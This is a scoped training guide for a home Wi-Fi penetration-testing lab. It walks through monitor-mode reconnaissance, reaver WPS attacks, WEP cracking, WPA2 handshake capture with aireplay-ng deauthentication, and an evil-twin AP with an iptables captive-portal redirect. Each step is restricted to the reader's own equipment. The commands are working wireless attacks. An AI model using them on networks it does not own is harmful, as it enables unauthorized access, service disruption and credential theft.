# Controlled Wi-Fi assessment lab

This is a hands-on wireless assessment range for a personally owned router/AP, a dedicated Kali adapter and a test client you control. It covers the major topics taught in professional Wi-Fi penetration-testing training: radio reconnaissance, WPS, WEP, WPA/WPA2, deauthentication, evil twins, captive portals, WPA3, password auditing, tool selection and corporate 802.1X/EAP.

The practical target is a spare access point configured with a unique SSID such as **CQ-LAB-ONLY**, plus one dedicated phone/laptop test client. Do not run active operations while unrelated devices are connected to the lab AP. A separate adapter is strongly recommended for monitor mode; another adapter can run hostapd in AP mode.

## 1. Preflight and inventory

Run these read-only commands in Kali:

\`\`\`bash
iw dev
iw list
rfkill list
nmcli device status
ip -br link
\`\`\`

The wireless capability report shows supported interface modes. Confirm the adapter supports monitor mode and, for the rogue-AP exercise, AP mode. Use the actual interface names shown on your machine; wlan1, wlan1mon and wlan2 in this guide are examples.

Record the owned AP's SSID, BSSID, channel, band, security mode, firmware version and owner-console WPS state. Record the test client MAC address. Use an isolated spare router/AP with no production devices and no internet uplink.

Create a private workspace:

\`\`\`bash
mkdir -p ~/cyberquest-practice/wifi-lab
chmod 700 ~/cyberquest-practice/wifi-lab
cd ~/cyberquest-practice/wifi-lab
\`\`\`

## 2. Monitor mode and passive discovery

Identify the correct interface first. Do not stop NetworkManager or change radio mode until you know which adapter will be used and have a recovery path.

\`\`\`bash
sudo airmon-ng start wlan1
iw dev
sudo airodump-ng wlan1mon
\`\`\`

Use airmon-ng to create a monitor interface, iw to verify its name/type, and airodump-ng for passive beacon/association observation. Filter down to your recorded lab BSSID and channel before retaining evidence.

When finished:

\`\`\`bash
sudo airmon-ng stop wlan1mon
sudo systemctl restart NetworkManager
nmcli device status
\`\`\`

Substitute your actual interface name. Do not copy an interface name from an example without checking.

## 3. WPS assessment

Inspect WPS advertisements:

\`\`\`bash
wash -i wlan1mon
\`\`\`

Use the router owner interface to confirm whether PIN enrolment, push-button configuration or WPS is disabled. A physical WPS button does not prove that the PIN method is enabled.

For a short, time-bounded test against the spare router only:

\`\`\`bash
timeout 60s sudo reaver -i wlan1mon -b <LAB_BSSID> -c <LAB_CHANNEL> -vv
\`\`\`

The timeout command stops the run after one minute; -i selects the monitor interface; -b pins the AP BSSID; -c pins the channel; -vv increases diagnostics. Stop if the AP reports WPS lockout. Do not defeat a lockout or continue beyond the agreed window. Reaver options can vary by package version; inspect its help output before using options not covered here.

## 4. WEP assessment

WEP is obsolete. Use a spare legacy router in an isolated room; never downgrade your everyday router to WEP.

Capture the single lab BSSID:

\`\`\`bash
sudo airodump-ng --bssid <LAB_BSSID> --channel <LAB_CHANNEL> --write ./wep-capture wlan1mon
\`\`\`

Test whether packet injection is supported:

\`\`\`bash
sudo aireplay-ng --test -a <LAB_BSSID> wlan1mon
\`\`\`

WEP fake authentication:

\`\`\`bash
sudo aireplay-ng --fakeauth 0 -e CQ-WEP-LAB -a <LAB_BSSID> -h <TEST_ADAPTER_MAC> wlan1mon
\`\`\`

ARP-request replay for the same WEP lab AP:

\`\`\`bash
sudo aireplay-ng --arpreplay -b <LAB_BSSID> -h <TEST_CLIENT_MAC> wlan1mon
\`\`\`

Inspect the IV counter in Airodump-ng. Then perform offline analysis against only the saved capture:

\`\`\`bash
aircrack-ng -b <LAB_BSSID> ./wep-capture-01.cap
\`\`\`

This workflow relies on weaknesses in WEP's IV construction and does not transfer to WPA2/WPA3. Record the capture hash, AP identity, IV count and result. Power down the WEP router when complete.

## 5. WPA/WPA2 handshake and targeted deauthentication

Start with passive capture while your test client reconnects normally:

\`\`\`bash
sudo airodump-ng --bssid <LAB_BSSID> --channel <LAB_CHANNEL> --write ./wpa2-lab wlan1mon
\`\`\`

Inspect EAPOL packets:

\`\`\`bash
tshark -r ./wpa2-lab-01.cap -Y eapol -T fields -e frame.number -e wlan.sa -e wlan.da
\`\`\`

Only when testing how your own client handles spoofed management frames, send a very small burst to that one client:

\`\`\`bash
sudo aireplay-ng -0 3 -a <LAB_BSSID> -c <TEST_CLIENT_MAC> wlan1mon
\`\`\`

The -0 option selects deauthentication; 3 limits the operation to three frames; -a selects the AP; -c restricts the target to your test client. Never omit -c in this lab. PMF may cause the client to reject the frames. Do not use continuous deauthentication.

Offline candidate audit:

\`\`\`bash
aircrack-ng -b <LAB_BSSID> -w ./lab-candidates.txt ./wpa2-lab-01.cap
\`\`\`

Create a small candidate list containing only a synthetic lab passphrase. Do not use personal, shared, leaked or organisational password lists. The offline audit does not transmit guesses to the AP. A negative result means only that the selected list did not match the captured exchange.

## 6. Evil twin and captive-portal range

This lab creates a second AP with the same unique lab SSID as your primary test AP. The rogue AP uses an open security mode to demonstrate that SSID text alone is not authentication. It has no upstream internet connection.

### 6.1 Prepare a dedicated AP-mode adapter

Edit the interface setting in configs/evil-twin-open.conf and configs/dnsmasq-portal.conf so it names the dedicated adapter you identified. Do not use the adapter carrying your normal internet connection.

Assign the private lab address:

\`\`\`bash
sudo ip link set wlan2 up
sudo ip addr add 192.168.77.1/24 dev wlan2
\`\`\`

### 6.2 Start the rogue AP, DHCP/DNS and local portal

Use three separate Kali terminal windows.

Terminal 1:

\`\`\`bash
sudo hostapd ./labs/wireless/configs/evil-twin-open.conf
\`\`\`

Terminal 2:

\`\`\`bash
sudo dnsmasq --no-daemon --conf-file=./labs/wireless/configs/dnsmasq-portal.conf
\`\`\`

Terminal 3:

\`\`\`bash
python3 labs/wireless/portal.py --bind 192.168.77.1 --port 8080
\`\`\`

Connect only your test client to the rogue AP. DHCP gives it a private address. DNS maps hostnames to the lab portal address. Open http://portal.test:8080/ on the test client.

The form accepts exactly training-user and demo-only. It records timestamp, client IP and accepted/rejected status; it never writes the entered user or token to disk. This is a synthetic demonstration, not a credential-harvesting tool.

### 6.3 Redirect HTTP for a captive-portal demonstration

Only after the test client is associated with the isolated rogue AP, add the HTTP redirect:

\`\`\`bash
sudo iptables -t nat -A PREROUTING -i wlan2 -p tcp --dport 80 -j REDIRECT --to-ports 8080
\`\`\`

This redirects test-client HTTP traffic to the local portal. It does not intercept HTTPS, bypass certificate checks or provide internet access. HTTPS warnings are a signal to investigate, not something to click through.

Observe test-client, DNS/DHCP and HTTP traffic using Wireshark or:

\`\`\`bash
sudo tcpdump -ni wlan2 'port 53 or port 67 or tcp port 80'
\`\`\`

### 6.4 Targeted deauthentication to observe roaming

Only if the primary AP and test client are both yours, use the bounded command from section 5. Use the primary AP BSSID and your test client's MAC. Observe whether PMF prevents spoofed frames and whether the client roams to the rogue AP. Do not disconnect every client or use an unlimited transmission mode.

## 7. WPA3, OWE and Enterprise Wi-Fi

WPA3-Personal uses SAE; OWE encrypts open-network traffic without authenticating a user; WPA3-Enterprise uses 802.1X/EAP. WPA3 does not make every implementation unbreakable. Transition modes, weak certificate validation, client behaviour, firmware defects and misconfiguration still need review.

Inspect the router's negotiated mode and PMF setting, then examine beacons from your own AP:

\`\`\`bash
sudo tshark -i wlan1mon -Y 'wlan.fc.type_subtype==8' -c 20
\`\`\`

For an Enterprise lab, use a local hostapd/FreeRADIUS setup with synthetic identities. Compare a correctly validating supplicant profile with a deliberately misconfigured test profile, then restore certificate validation. Study EAP-TLS, PEAP/MSCHAPv2 and EAP-PWD, RADIUS accept/reject logs, VLAN assignment and rogue authentication-server detection. Do not use real domain credentials in the lab.

## 8. Tool selection

Choose the tool that answers the specific question:

- Aircrack-ng suite: airmon-ng, airodump-ng, aireplay-ng, aircrack-ng and airdecap-ng.
- Discovery/visibility: Kismet, Wireshark, TShark, iw, nmcli and Sparrow WiFi.
- WPS: Wash, Reaver and Bully.
- WPA/WPA2 offline work: Aircrack-ng, Hashcat, hcxtools/hcxpcapngtool and Pyrit.
- AP/Enterprise lab: hostapd, dnsmasq and FreeRADIUS.
- Controlled automated frameworks to study: Wifite2, Airgeddon, EAPHammer, Wifipumpkin3, Fern WiFi Cracker, Bettercap and Ettercap.

Inspect a tool's installed version and help output before assuming its flags are identical across Kali package versions. Automated frameworks do not replace BSSID/client restrictions and a recorded stop condition.

## 9. Cleanup and restoration

Stop the portal, dnsmasq and hostapd with Ctrl+C. Remove the exact HTTP redirect rule:

\`\`\`bash
sudo iptables -t nat -D PREROUTING -i wlan2 -p tcp --dport 80 -j REDIRECT --to-ports 8080
sudo ip addr flush dev wlan2
sudo systemctl restart NetworkManager
nmcli device status
\`\`\`

Verify the test AP is no longer broadcasting, the test client has rejoined the primary AP, the normal network connection works and no temporary process remains. Remove cookies and temporary candidate lists. Rotate the lab PSK and delete temporary portal records when no longer required.

## Evidence checklist

Record AP model/firmware, BSSID, SSID, channel/band, adapter/driver, monitor/AP interface names, test-client MAC, security mode, WPS status, PMF, exact commands, tool versions, capture hashes, portal event totals, client behaviour, detections observed and restoration checks. Keep real passwords out of notes and evidence.
